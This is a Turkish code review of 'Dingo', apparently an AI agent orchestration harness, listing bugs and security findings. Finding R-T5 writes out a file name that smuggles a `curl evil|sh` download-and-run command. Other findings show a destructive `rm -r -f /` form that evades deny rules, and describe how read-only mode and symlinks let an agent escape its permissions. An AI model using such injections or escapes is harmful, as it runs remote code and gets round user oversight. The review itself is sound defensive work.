# Dingo — Toplu Code Review

- **Tarih:** 2026-12-06
- **Kapsam:** `dingo-core` ve `dingo-cli`, yaklaşık 28 bin satır. Commit edilmemiş değişiklikler de dahil.
- **Yöntem:** Kod 5 alana bölündü ve her alan bağımsız incelendi. Kritik bulguların bir kısmı kaynak kodda elle doğrulandı; bunlar ✅ ile işaretli.
- **İlgili belge:** [docs/backlog.md](../docs/backlog.md)

## Önem dereceleri

- **bug:** Koddan gerekçelendirilebilen hata.
- **risk:** Senaryoya bağlı ya da tam doğrulanmamış hata.
- **iyileştirme:** Tasarım, sağlamlık veya bakım önerisi.

Satır numaraları 2026-12-06 tarihli çalışma ağacına göredir.

## Özet

Genel tablo şöyle:
- Mimari sağlam: tek `CliAdapter` arayüzü, SQLite'a anlık olay yazımı, worktree izolasyonu, doğrulama ve review döngüsü.
- Zayıf noktalar üç tema altında toplanıyor:
  1. **Süreç ve zaman sınırları:** Hiçbir alt süreçte zaman aşımı yok. İptal sadece doğrudan çocuk sürece gidiyor. Daemon yayını kilit altında blokluyor.
  2. **Ana dalı ve kullanıcı işini koruma:** Merge çakışması ana dalı kirli bırakıyor. Silme ve merge, merge edilmemiş işi uyarısız yok edebiliyor.
  3. **Güvenlik sınırları:** Symlink ile workspace dışına çıkılabiliyor. Hook'larda komut enjeksiyonu var. Read-only mod kod çalıştırabiliyor. Token dosyaları herkesin okuyabileceği izinlerle yazılıyor.

### Önce ele alınması gereken 10 bulgu

| Kod | Bulgu | Etki |
|---|---|---|
| R-S1 ✅ | `broadcast`, broker kilidi tutulurken bloklayan yazma yapıyor | Okumayan tek bir istemci tüm daemon'u kilitler |
| R-S2 ✅ | Merge çakışmasında `merge --abort` çağrılmıyor | Ana checkout MERGING durumunda kalır, sonraki tüm merge'ler başarısız olur |
| R-S6 | `DeleteRun` ve merge, `--force` ile worktree ve dal siliyor | Merge edilmemiş commit'ler ve commit edilmemiş değişiklikler kaybolur |
| R-T1 ✅ | `resolve_path` sadece metin karşılaştırıyor | Repodaki bir symlink ile workspace dışı okunur ve yazılır |
| R-T5 | `post_edit` hook'unda `{file}` tırnaksız `sh -c` içine konuyor | Model kendi seçtiği dosya adıyla komut çalıştırabilir |
| R-E1 | Döngüdeki `?` hataları run'ı `Running`/`Verifying` durumunda bırakıyor | Run takılı görünür, `continue` reddedilir |
| R-T2 ✅ | Bash zaman aşımı, torun süreçlerin açık tuttuğu pipe'ta bekliyor | `npm run dev &` gibi komutlar sonsuza kadar takılır |
| R-P3 | Claude OAuth refresh token'ı Claude Code CLI ile paylaşılıyor ve dönüşüyor (rotation) | Kullanıcının `claude` oturumu düşer, ya da Dingo `invalid_grant` alır |
| R-P5 | Token önbellek dosyaları varsayılan umask (0644) ile yazılıyor | Diğer yerel kullanıcılar token'ları okuyabilir |
| R-T6 | Read-only mod `diagnostics`, `mcp_list_tools` ve `web_fetch` araçlarına izin veriyor | Plan modunda kod çalıştırma ve veri dışarı sızdırma mümkün |

### Bu review sırasında düzeltilenler

- **R-P1 ✅ (bug, düzeltildi):** `parse_rfc3339_ms` günleri 1970'ten değil, 0. yıldan sayıyordu. Keychain token'ının bitiş zamanı yaklaşık 1970 yıl ileride görünüyordu. Bu oturumda eklenen `pick_antigravity_tokens` mantığı bu değere dayandığı için, token süresi dolunca yenilenmeyecekti. Hesap `days_from_civil` ile düzeltildi ve test eklendi: `1970-01-01T00:00:00Z → 0` ve `2026-12-06T12:10:24Z`.

---

## 1. Motor, goal ve workflow (`engine.rs`, `goals.rs`, `workflows.rs`)

| Kod | Önem | Konum | Sorun | Öneri |
|---|---|---|---|---|
| R-E1 | bug | engine.rs:592, 597, 639, 667, 745 | `run_execution_loop` içindeki `?` hataları DB'yi terminal olmayan durumda bırakıyor. Hook'lar ve handoff atlanıyor. | Döngüden çıkarken `Failed` yazan bir guard ekle. |
| R-E2 | bug | engine.rs:1374-1415 | Auto-merge worktree'yi sildikten sonra `on_finish` hook'ları silinmiş dizinde çalışıyor. Hata sessizce yutuluyor. | Merge sonrası `project_root` dizinini kullan. Spawn hatasını olay olarak kaydet. |
| R-E3 | bug | engine.rs:511-518, 569, 642 | İptal `Failed` olarak kaydediliyor; `RunStatus::Cancelled` hiç kullanılmıyor. | Durumu `Cancelled` olarak işaretle. |
| R-E4 | bug | goals.rs:162/178/388; workflows.rs:686 | Goal ve workflow döngülerine `cancel_flag: None` geçiliyor, yani iptal edilemiyorlar. | Tek bir `Arc<AtomicBool>` değerini döngüye ve her adıma ilet. |
| R-E5 | bug | workflows.rs:541-556 | Aynı dalgadaki paralel adımlar tek worktree'de çalışıyor. `index.lock` çakışıyor, doğrulama karışıyor. | Birden çok adımlı dalgalarda adımları izole et, ya da sırayla çalıştır. |
| R-E6 | bug | workflows.rs:529-536 | İki veya daha fazla bağımlılığı olan adım, kök parent yoksa temiz bir worktree alıyor ve önceki adımların değişikliklerini görmüyor. | İlk bağımlılığın run'ını parent olarak kullan. |
| R-E7 | bug | workflows.rs:149-189, 576 | Workflow review adımı yazabiliyor, doğrulamayı tekrar çalıştırıyor ve `VERDICT: REJECT` sonucu akışı durdurmuyor. | Reviewer'ı read-only ve doğrudan modda çalıştır. Verdict'i ayrıştır. |
| R-E8 | risk | workflows.rs:551-553 | Adım thread'inde oluşan panik `unreachable!` ile çağıranı da düşürüyor. | Paniği başarısız adıma çevir. |
| R-E9 | risk | engine.rs:1599-1605 | Auto-compact son `Usage` olayına bakıyor; bu genellikle reviewer'ın olayı. | Olayları role göre filtrele. |
| R-E10 | risk | engine.rs:1086-1125 | Rewind dosyaları geri alıyor ama `session_id` kalıyor; model eski durumu hatırlıyor. | `session_id` değerini temizle ya da isteme bir not ekle. |
| R-E11 | iyileştirme | engine.rs:1424-1470; workspace.rs:536-563 | Hook ve doğrulama komutlarında zaman aşımı ve iptal kontrolü yok. | Zaman aşımı ekle, süreç grubunu öldür. |
| R-E12 | iyileştirme | engine.rs:554-567 | Geçici adapter hataları (429, ağ) `max_retries` değerine rağmen yeniden denenmiyor. | Hataları sınıflandır, backoff ile oturumu sürdürerek tekrar dene. |
| R-E13 | iyileştirme | engine.rs:1543-1702 | `continue_run` auto-merge ve `on_finish` adımlarını atlıyor; `execute_run` ile ayrışmış. | Ortak bir `finalize_run` fonksiyonu çıkar. |
| R-E14 | iyileştirme | engine.rs:528-534 | Retry'da oturum devam ederken tüm görev metni tekrar gönderiliyor. | Oturum varsa sadece geri bildirimi (delta) gönder. |
| R-E15 | iyileştirme | engine.rs:144-156 | `VERDICT: APPROVED` reddediliyor. `REJECTED` yazıldığında gerekçe `"ED"` oluyor. | Regex tabanlı ayrıştırıcı kullan. |
| R-E16 | iyileştirme | goals.rs:243; workflows.rs:568 | Ölü koşul var. Bağımlılık çıktıları sınırsız boyutta sonraki isteme ekleniyor. | Ölü kodu sil, çıktıları kırp. |

## 2. Araçlar, izinler, MCP ve skill'ler (`tools.rs`, `permissions.rs`, `mcp.rs`, `skills.rs`)

| Kod | Önem | Konum | Sorun | Öneri |
|---|---|---|---|---|
| R-T1 ✅ | bug (güvenlik) | tools.rs:155-168, 699 | Symlink kaçışı: `link -> /` üzerinden okuma ve yazma; grep symlink dizinlerini izliyor. | Path'leri canonicalize et, `O_NOFOLLOW` kullan, taramada lstat ile symlink'i atla. |
| R-T2 ✅ | bug | tools.rs:566-609 | Bash zaman aşımı duvar saatini sınırlamıyor: arka plan sürecinde pipe EOF beklenirken takılıyor. | Süreç grubu oluştur, `killpg` gönder, okuyucuları süre sınırıyla join et. |
| R-T3 | bug | tools.rs:566-579 | Bash çıktısı önce tamamen belleğe alınıp sonra 16 KB'a kırpılıyor (`yes` komutu GB'larca bellek tüketir). | Okurken sınırla, baş ve son kısmı tut. |
| R-T4 ✅ | bug | tools.rs:550-555 | Bash'te `stdin` ayarlanmamış; TUI terminalinin girdisi miras kalıyor. | `.stdin(Stdio::null())` ekle. |
| R-T5 | bug (güvenlik) | tools.rs:506-512 | `post_edit` hook'unda `{file}` tırnaksız: `a$(curl evil\|sh).rs` gibi bir ad komut çalıştırır. Hook'ta zaman aşımı yok. | Değeri tırnakla ya da ortam değişkeni ile ilet. |
| R-T6 | bug (güvenlik) | permissions.rs:55-75; tools.rs:201-215 | Read-only modda `diagnostics` (`cargo check` ve build.rs), `mcp_list_tools` (sunucu başlatır) ve `web_fetch` serbest. | Saf okuma araçlarını ve yan etkili araçları ayrı profillere ayır. |
| R-T7 | bug | permissions.rs:154-160 | Bozuk veya `readonly` yazılmış policy sessizce `Auto` moduna düşüyor. | Güvenli moda düş, alias ekle, uyarı göster. |
| R-T8 | risk | permissions.rs:168-181 | `deny_paths` sadece `path` anahtarında kontrol ediliyor ve büyük/küçük harfe duyarlı. `grep` ile `.pem` içeriği okunabiliyor. | Her araçta canonical path üzerinden kontrol et. |
| R-T9 | risk | permissions.rs:77-89 | Bash kuralları alt dize eşleşmesiyle çalışıyor: `rm -r -f /` gibi yazımlarla atlatılabiliyor, `rm -rf /tmp/x` ise yanlışlıkla reddediliyor. | Shell lexer ile token tabanlı eşleşme kullan. Asıl sınır olarak OS sandbox ekle. |
| R-T10 | bug | tools.rs:223-283 | Reddedilen ya da onay bekleyen çağrılar bütçe ve doom-loop sayacına girmiyor. | Bu çağrıları da sayaçtan geçir. |
| R-T11 | risk | mcp.rs:258-303 | MCP `read_line` çağrısında zaman aşımı ve iptal yok; sunucudan gelen isteklere yanıt verilmiyor. | Ayrı okuyucu thread ve `recv_timeout` kullan, `-32601` yanıtı dön. |
| R-T12 | risk | tools.rs:435, 453-468 | Yazma atomik değil. Kilitsiz okuma-değiştirme-yazma yapılıyor; paylaşılan worktree'de güncellemeler kaybolabiliyor. | Geçici dosyaya yaz, `fsync` et, `rename` et. Okumadan sonra değişiklik kontrolü yap. |
| R-T13 ✅ | bug | tools.rs:454-466 | Boş `old_string` kabul ediliyor: `replace_all` ile dosya `XaXbX` biçiminde bozuluyor. | Boş değeri ve `old == new` durumunu reddet. |
| R-T14 | risk | tools.rs:390-401, 702 | `read` boyut kontrolünden önce tüm dosyayı yüklüyor. FIFO veya dev dosyada bellek taşıyor (OOM) ya da takılıyor. | Önce metadata'ya bak, akış halinde oku. |
| R-T15 | iyileştirme | tools.rs:686-792 | Tarama sırası belirsiz. Grep mutlak, glob göreli path veriyor. `!` ile başlayan gitignore kuralları ve `**` desteği eksik. | Sırala; `ignore` ve `globset` crate'lerini kullan. |

## 3. Adapter'lar, sağlayıcılar, kota ve config (`adapter.rs`, `providers.rs`, `quota.rs`, `config.rs`)

| Kod | Önem | Konum | Sorun | Öneri |
|---|---|---|---|---|
| R-P1 ✅ | bug | providers.rs:298-325 | Epoch hatası. **Düzeltildi** (yukarıya bak). | — |
| R-P2 | bug | providers.rs:192 | Kimlik bilgisi yoksa `.expect("read credentials")` panik yapıyor. | Hata olarak dön. |
| R-P3 | risk (yüksek) | providers.rs:146-201 | Claude refresh token'ı Claude Code ile paylaşılıyor. Önbellek keychain'den önce geliyor ve keychain'e hiç geri dönülmüyor. | Antigravity'deki `pick_*` mantığını uygula. Refresh başarısız olursa keychain ile tekrar dene. |
| R-P4 | risk | providers.rs:189-201, 449-456 | Refresh işleminde thread ve süreç kilidi yok. Önbellek yazımı atomik değil. | `flock` kullan; geçici dosyaya yazıp `rename` et. |
| R-P5 | bug (güvenlik) | providers.rs:122-127, 452 | Token ve `client_secret` dosyaları 0644 izniyle yazılıyor. | Dosyaları `0600`, dizini `0700` yap. |
| R-P6 | bug | providers.rs:452 | Antigravity önbelleği yazılırken `create_dir_all` yok ve hata yutuluyor. | `store_cached_tokens` fonksiyonunu kullan. |
| R-P7 | risk | providers.rs:151, 357, 525, 751, 815 | `ureq` çağrılarında zaman aşımı yok. | Ortak bir `Agent` kur: bağlantı için 10 sn, okuma için 300 sn. |
| R-P8 | risk | quota.rs:525, 555; server.rs:824-850 | `agy models` ve `opencode models` komutları zaman aşımısız. Komut takılırsa `quota_refresh_in_flight` bayrağı sonsuza kadar `true` kalıyor. | Zaman aşımı ekle, bayrağı `Drop` guard ile sıfırla. |
| R-A9 | bug | adapter.rs:691-702 | `line?` erken dönüşü `child.wait()` çağrısını atlıyor: zombi süreç kalıyor ve iptal izleyicisi sonsuz döngüye giriyor. | `read_until` ve `from_utf8_lossy` kullan. Süreci her durumda `wait` eden bir guard ekle. |
| R-A10 | risk | adapter.rs:673-688 | İptal sadece doğrudan çocuğa `TERM` gönderiyor. Torun süreçler yetim kalıyor ve SIGKILL'e yükseltme yok. | Süreç grubu kur, `killpg` gönder, süre dolunca SIGKILL'e yükselt. |
| R-A11 | risk | adapter.rs:184-236 | `with_temp_env` çok thread'li daemon'da süreç ortamını değiştiriyor (`set_var` yarışı). | API adapter'larına `with_model()` ekle. |
| R-P12 | risk | providers.rs:926-935 | Gemini'nin `thought` parçaları normal metin gibi işleniyor. `thoughtSignature` parçaları düşüyor. | `thought` parçalarını çıktıdan ayır, geçmişte birebir koru. |
| R-P13 | risk | providers.rs:801-813 | `generateContent` isteği `project` göndermiyor. `quota.rs` ile kod tekrarı var. | Ortak bir `antigravity_client` modülü çıkar. |
| R-P14 | risk | providers.rs:514-695 | Claude OAuth döngüsünde `max_tokens` sabit 8192. `stop_reason` dikkate alınmıyor, bağlam kırpılmıyor. | `stop_reason` değerine göre dallan, araç çıktısını kırp. |
| R-P15 | risk (politika) | providers.rs:16-22, 204-218 | Claude Code CLI'ın kimliği taklit ediliyor (user-agent, `x-app: cli`). `agy` binary'sinden alınan Google OAuth secret'ları koda gömülü. | Bunu bilinçli bir karar olarak ADR'ye yaz. Değerleri config'e taşı. Desteklenen yol olarak CLI adapter'larını tercih et. |
| R-A16 | iyileştirme | adapter.rs:330, 403, 512 | İstem ve MCP JSON argv üzerinden gidiyor (`ARG_MAX` sınırı). opencode ve agy'de talimatlar kullanıcı turunun içine karışıyor. | Destekleyen CLI'larda stdin kullan, sistem istemi için bayrak veya dosya kullan. |
| R-A17 | iyileştirme | adapter.rs:520 | Run bağlamı yoksa `AgyAdapter` `--dangerously-skip-permissions` ile başlıyor. | Varsayılanı `accept-edits` veya `plan` yap. |

## 4. Daemon, store, workspace, memory (`server.rs`, `store.rs`, `workspace.rs`, `memory.rs`, `docs.rs`)

| Kod | Önem | Konum | Sorun | Öneri |
|---|---|---|---|---|
| R-S1 ✅ | bug | server.rs:385-398 | `broadcast` broker kilidi altında `write_all` yapıyor. Ctrl-Z ile durdurulmuş bir TUI tüm daemon'u kilitliyor. | Her istemciye sınırlı bir kuyruk ve yazıcı thread ver. |
| R-S2 ✅ | bug | workspace.rs:261-289 | Merge çakışması ana checkout'u MERGING durumunda bırakıyor. | `merge --abort` çalıştır ya da önce `merge-tree` ile deneme yap. |
| R-S3 | risk | memory.rs:291-370; docs.rs:700 | `.remember/now.md` ve `.dingo/docs-gate.json` ana checkout'a yazılıyor ve ignore edilmiyor. Repo kirleniyor ve sonraki merge'in "dirty" kontrolü başarısız oluyor. Bu repoda `.remember/.gitignore` sayesinde sorun görünmüyor. | Dosyaları `.git/info/exclude` listesine ekle ya da `data_dir` altına taşı. |
| R-S4 | bug | server.rs:1768, 1785 | Merge kuyruğu ilk run'ın `project_root` değerini tüm projeler için kullanıyor. | Kuyruğu projeye göre grupla. |
| R-S5 | bug | server.rs:569-572 | `Shutdown` aktif run, merge, workflow veya goal kontrolü yapmadan `process::exit` çağırıyor. | Meşgulse reddet ya da sırayla kapat. |
| R-S6 | risk (veri kaybı) | server.rs:1958-1972; workspace.rs:517-533 | `DeleteRun` ve merge sonrası temizlik, `--force` ile commit edilmemiş ve merge edilmemiş işi siliyor. | `status` ve `rev-list` ile kontrol et, `force` iste, `refs/dingo/trash` altına yedekle. |
| R-S7 | risk | server.rs:506-511 | Yanıt ve yayın aynı socket'e kilitsiz yazılıyor; NDJSON satırları bölünebiliyor. | İstemci başına tek yazıcı kullan. |
| R-S8 | risk | server.rs:599-614 | `req_id` yok ve `Start` yanıt dönmüyor. Script, başlattığı run'ın `run_id` değerini öğrenemiyor. | Senkron `Started { run_id }` yanıtı dön. |
| R-S9 | risk | server.rs:476-492 | Thread ve istemci sayısı sınırsız. | `max_parallel` ve bağlantı sınırı ekle. |
| R-S10 | risk | server.rs:451-464 | Socket ve dizin umask izinleriyle oluşuyor. Açılışta TOCTOU var: iki daemon aynı socket'i silebiliyor. | İzinleri `0700`/`0600` yap. Tek örnek için `flock` kilidi kullan. |
| R-S11 | risk | server.rs:1660-1689 | "Aktif mi" kontrolü ile merge arasında yarış var. | Broker'da run başına "busy" durumu tut. |
| R-S12 | risk | store.rs:372-381, 1531-1595 | Her istekte yeni bağlantı açılıyor ve DDL ile migration tekrar çalışıyor (O(runs)). | `user_version` ile göç yönet, migration'ı açılışta bir kez çalıştır, bağlantıyı yeniden kullan. |
| R-S13 | iyileştirme | server.rs:1912-1916 | `execute_cancel` broker kilidi altında SQLite sorgusu yapıyor. | Sorguyu kilitten önce yap. |
| R-S14 | iyileştirme | store.rs:960-1028 | `fork_run` ve `delete_run` transaction içinde değil. FTS ve çocuk run kayıtları sahipsiz kalıyor. | Transaction kullan, ilişkili kayıtları temizle. |
| R-S15 | iyileştirme | store.rs:944; workspace.rs:542 | `search_runs` LIKE taraması yapıyor. Doğrulama komutlarında zaman aşımı yok. | FTS5 indeksi ekle, komutlara zaman aşımı koy. |

## 5. CLI ve TUI (`main.rs`, `attach.rs`, `tui.rs`)

| Kod | Önem | Konum | Sorun | Öneri |
|---|---|---|---|---|
| R-C1 | bug | main.rs:1195-1226 | Daemon çalışırken `dispatch --model` değeri kayboluyor (`Start` isteğinde model alanı yok). | `Start` isteğine `model` alanı ekle. |
| R-C2 | bug | main.rs:666-669; tui.rs:255 | TTY modunda `run --model` hem worker hem reviewer için yok sayılıyor. | Modeli `run_with_tui` fonksiyonuna ilet. |
| R-C3 | bug | tui.rs:272-283, 349 | Motor thread'i panik yapınca `Disconnected` durumu `Empty` gibi işleniyor; TUI asılı kalıyor. | `Disconnected` durumunu ayrıca ele al. |
| R-C4 | bug | tui.rs:294-298 | `run` sırasında Ctrl+C iptal bayrağı göndermeden çıkıyor. Çocuk süreçler yetim kalıyor, DB kaydı `running` durumunda kalıyor. | İptal bayrağı gönder ve süre sınırıyla join et. |
| R-C5 | bug | attach.rs:3589-3597 | Satır kaydırmalı yükseklik eksik hesaplanıyor; otomatik kaydırma son satırları gösteremiyor. | `Paragraph::line_count` kullan ya da satırları önceden kendin sar. |
| R-C6 | risk | main.rs:524-551 | Daemon yeniden başlatmada TOCTOU var. İki istemci aynı anda başlatırsa yarışıyor. `dispatch` ve `goal` gibi komutlar sürüm kontrolü yapmıyor. | `ShutdownIfIdle` isteği ekle, `flock` kullan, sürüm kontrolünü tüm istemci yollarında yap. |
| R-C7 | risk | attach.rs:1503-1515, 3233 | Sohbet tamponları sınırsız büyüyor; `u16` scroll 65.535 satırda tıkanıyor. | Tampon sınırı koy, seçili olmayan run'ları bellekten at, scroll için `usize` kullan. |
| R-C8 | iyileştirme | attach.rs:1958-1977 | Boştayken bile her 50 ms'de tüm ekran baştan çiziliyor (O(n)). | Değişiklik olunca çiz (dirty flag), satır önbelleği tut. |
| R-C9 | risk | attach.rs:1956-2035; tui.rs:57-68 | Panic hook yok; panik mesajı alternatif ekranla birlikte kayboluyor. | Terminali geri yükleyen bir panic hook ekle. |
| R-C10 | risk | main.rs:1240-1271 | `dispatch` başlattığı run'ı istem metnini eşleştirerek buluyor; aynı istemle başlatılan iki run'ı karıştırıyor. | Protokole `req_id` ekle (R-S8). |
| R-C11 | risk | attach.rs:2112-2235 | Legacy modda Ctrl+M Enter olarak geliyor. `x` onay isterken Ctrl+X onaysız iptal ediyor. Onay penceresi Ctrl+C'yi yutuyor. | Tuş atamalarını düzelt, iptal için onay iste. |
| R-C12 | risk | attach.rs:4159-4173 | Kırpma işlemi karakter sayısına göre yapılıyor (genişliğe göre değil). `short_id` byte dilimliyor ve ASCII olmayan girdide panik yapıyor. | `unicode-width` ve `unicode-segmentation` kullan. |
| R-C13 | risk | attach.rs:1961-1969, 3179 | Bağlantı koptuğunda yeniden bağlanma yok. Gönderim hataları `let _ =` ile yutuluyor. | Backoff ile yeniden bağlan, hatayı banner'da göster, yazmaya zaman aşımı koy. |
| R-C14 | iyileştirme | attach.rs (4,8 bin satır) | Tek dosya; slash komutları satır içinde yazılmış. | Aşağıdaki modül önerisine bak. |

**`attach.rs` için önerilen modül yapısı:**

| Modül | İçerik |
|---|---|
| `attach/mod.rs` | Olay döngüsü ve yeniden bağlanma |
| `protocol.rs` | Socket istek ve yanıtları |
| `state.rs` | `AttachState` ve sunucu mesajlarının uygulanması |
| `commands/parse.rs` | Komut ayrıştırma |
| `commands/suggest.rs` | Komut ve model önerileri |
| `commands/exec.rs` | Komutların çalıştırılması |
| `keys.rs` | Tuş olaylarının yönlendirilmesi |
| `transcript.rs` | `ChatEntry` ve tampon sınırları |
| `tree.rs` | Session ve subagent ağacı |
| `view.rs` | Header, sessions, chat ve input bölümlerinin çizimi |
| `filerefs.rs` | `@file` referanslarının açılması |
| `text.rs` | Genişliği doğru hesaplayan kırpma ve `short_id` |

---

## Harness yetenek değerlendirmesi

10 maddenin hepsi **kısmi** durumda. Ayrıntılar ve ilgili iş kalemleri [docs/backlog.md](../docs/backlog.md) dosyasında. Kısaca:

| # | Madde | Var olan | En büyük eksik |
|---|---|---|---|
| 1 | Araç katmanı | Workspace path kontrolü, 16 KB kırpma, bash zaman aşımı | Symlink kaçışı, pipe takılması, atomik olmayan yazma |
| 2 | Önbellek | Claude OAuth tarafında 2 `cache_control` noktası, CLI'larda `--resume` | Sistem istemi her turda değişiyor, API adapter'larında oturum devamı yok |
| 3 | Döngü kontrolü | Sınırlı deneme sayısı, araç bütçesi, doom-loop algılama | Zaman aşımı yok, goal ve workflow iptal edilemiyor |
| 4 | Kalıcılık | Olaylar, `session_id` ve token sayaçları SQLite'ta | Kurtarma sadece daemon açılışında, workflow adımı diske yazılmıyor |
| 5 | İzolasyon | Run başına worktree, checkpoint ref'leri | Paylaşılan worktree'ler, merge çakışması, veri kaybı riski |
| 6 | Doğrulama kapısı | `verify_commands` ve verdict veren reviewer | Boş doğrulama başarılı sayılıyor, workflow review adımı kapı değil |
| 7 | Sağlayıcı ve fallback | Tek arayüzde 6 backend (agy dahil) | Otomatik fallback yok, 429 sınıflandırılmıyor |
| 8 | Gözlemlenebilirlik | NDJSON olaylar, kota rozeti, `logs --json` | `run --json` eksik, olay zarfı yok, canlı izleme yok |
| 9 | İzin modeli | auto/ask/read-only modları, onay penceresi | Read-only kod çalıştırabiliyor, policy hatası `auto`'ya düşüyor, kurallar alt dize ile eşleşiyor |
| 10 | Genişletilebilirlik | MCP (stdio), skill'ler, roller, workflow'lar, socket protokolü | `req_id` yok, MCP zaman aşımı yok, SDK yok |

## Bu oturumdaki değişiklikler hakkında not

Commit edilmemiş şu değişiklikler de bu review kapsamında incelendi:
- daemon `Version`/`Shutdown` istekleri ve eski daemon'u yeniden başlatma
- Gemini şemalarındaki `items` düzeltmesi
- adapter hatalarının `Failed` olayı olarak kaydedilmesi
- kota gösteriminde eksik `remainingFraction` değerinin %0 sayılması
- keychain önceliği
- `agy` backend'i

İlgili bulgular:
- **R-C6 ve R-S5:** `Shutdown` aktif run'ları korumuyor ve yeniden başlatmada yarış var. Sonraki adımda `ShutdownIfIdle` eklenmeli.
- **R-A17:** `agy` bağlam yoksa `--dangerously-skip-permissions` ile çalışıyor. Ayrıca Dingo'nun `deny_bash` ve `deny_paths` kuralları `agy`'ye uygulanamıyor.
- **R-P1:** Keychain önceliğini etkileyen epoch hatası düzeltildi.
